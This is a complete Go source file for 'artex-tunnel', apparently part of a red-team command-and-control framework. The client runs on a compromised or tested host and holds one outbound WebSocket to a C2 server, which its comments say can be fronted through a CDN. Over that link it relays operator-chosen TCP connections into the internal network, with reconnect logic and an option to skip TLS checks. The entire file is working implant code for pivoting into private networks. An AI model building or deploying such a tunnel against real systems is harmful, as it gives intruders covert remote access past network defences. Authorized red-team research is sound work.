// artex-tunnel is the C2 intranet-proxy client. It runs on a (authorized)
// target, keeps ONE outbound WebSocket to the ARTEX server (CDN-frontable),
// and turns each smux stream into a real TCP connection to the intranet
// destination named on the stream's first line. Build: static, no cgo, no
// config files.
//
//	artex-tunnel -url wss://c2.example.com/api/c2/tunnel/ws -token tun_xxx [-insecure]
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strings"
	"time"

	"github.com/gorilla/websocket"
	"github.com/xtaci/smux"
)

var (
	wsURL    = flag.String("url", "", "tunnel websocket endpoint (wss://...)")
	token    = flag.String("token", "", "tunnel token")
	insecure = flag.Bool("insecure", false, "skip TLS verification (self-signed origin)")
)

func main() {
	flag.Parse()
	if *wsURL == "" || *token == "" {
		fmt.Fprintln(os.Stderr, "usage: artex-tunnel -url wss://host/api/c2/tunnel/ws -token tun_xxx [-insecure]")
		os.Exit(2)
	}
	// reconnect loop: the server closes the socket on tunnel stop; brief
	// network blips heal transparently. Give up after 10 straight failures.
	fails := 0
	for {
		if err := runOnce(); err != nil {
			fails++
			if fails >= 10 {
				fmt.Fprintln(os.Stderr, "artex-tunnel: giving up after retries:", err)
				os.Exit(1)
			}
			time.Sleep(time.Duration(fails) * 2 * time.Second)
		} else {
			fails = 0
			time.Sleep(2 * time.Second)
		}
	}
}

func runOnce() error {
	header := http.Header{}
	header.Set("X-Tunnel-Token", *token)
	dialer := &websocket.Dialer{
		HandshakeTimeout: 20 * time.Second,
	}
	if *insecure {
		dialer.TLSClientConfig = &tls.Config{InsecureSkipVerify: true}
	}
	ws, _, err := dialer.Dial(*wsURL, header)
	if err != nil {
		return err
	}
	conn := &wsConn{ws: ws}
	cfg := smux.DefaultConfig()
	cfg.KeepAliveInterval = 10 * time.Second
	cfg.KeepAliveTimeout = 30 * time.Second
	sess, err := smux.Client(conn, cfg)
	if err != nil {
		_ = conn.Close()
		return err
	}
	defer sess.Close()
	for {
		stream, err := sess.AcceptStream()
		if err != nil {
			return err
		}
		go handleStream(stream)
	}
}

// handleStream reads the first line ("host:port"), dials, relays.
func handleStream(stream *smux.Stream) {
	defer stream.Close()
	target, err := bufio.NewReader(stream).ReadString('\n')
	if err != nil {
		return
	}
	target = strings.TrimSpace(target)
	if _, _, err := net.SplitHostPort(target); err != nil {
		return
	}
	dst, err := net.DialTimeout("tcp", target, 15*time.Second)
	if err != nil {
		return
	}
	defer dst.Close()
	relay(stream, dst)
}

func relay(a, b net.Conn) {
	done := make(chan struct{}, 2)
	cp := func(dst io.Writer, src io.Reader) {
		_, _ = io.Copy(dst, src)
		done <- struct{}{}
	}
	go cp(a, b)
	go cp(b, a)
	<-done
	_ = a.SetDeadline(time.Now())
	_ = b.SetDeadline(time.Now())
}

// wsConn adapts the gorilla message API to a net.Conn stream.
type wsConn struct {
	ws *websocket.Conn
	r  io.Reader
	wm chan struct{}
}

func (c *wsConn) Read(p []byte) (int, error) {
	for {
		if c.r == nil {
			mt, r, err := c.ws.NextReader()
			if err != nil {
				return 0, err
			}
			if mt != websocket.BinaryMessage && mt != websocket.TextMessage {
				continue
			}
			c.r = r
		}
		n, err := c.r.Read(p)
		if n > 0 {
			return n, nil
		}
		if err == io.EOF {
			c.r = nil
			continue
		}
		if err != nil {
			return 0, err
		}
	}
}

func (c *wsConn) Write(p []byte) (int, error) {
	if c.wm == nil {
		c.wm = make(chan struct{}, 1)
		c.wm <- struct{}{}
	}
	select {
	case <-c.wm:
	case <-time.After(15 * time.Second):
		return 0, fmt.Errorf("write lock timeout")
	}
	defer func() { c.wm <- struct{}{} }()
	w, err := c.ws.NextWriter(websocket.BinaryMessage)
	if err != nil {
		return 0, err
	}
	if _, err := w.Write(p); err != nil {
		_ = w.Close()
		return 0, err
	}
	if err := w.Close(); err != nil {
		return 0, err
	}
	return len(p), nil
}

func (c *wsConn) Close() error                          { return c.ws.Close() }
func (c *wsConn) LocalAddr() net.Addr                   { return c.ws.LocalAddr() }
func (c *wsConn) RemoteAddr() net.Addr                  { return c.ws.RemoteAddr() }
func (c *wsConn) SetDeadline(time.Time) error           { return nil }
func (c *wsConn) SetReadDeadline(time.Time) error       { return nil }
func (c *wsConn) SetWriteDeadline(time.Time) error      { return nil }
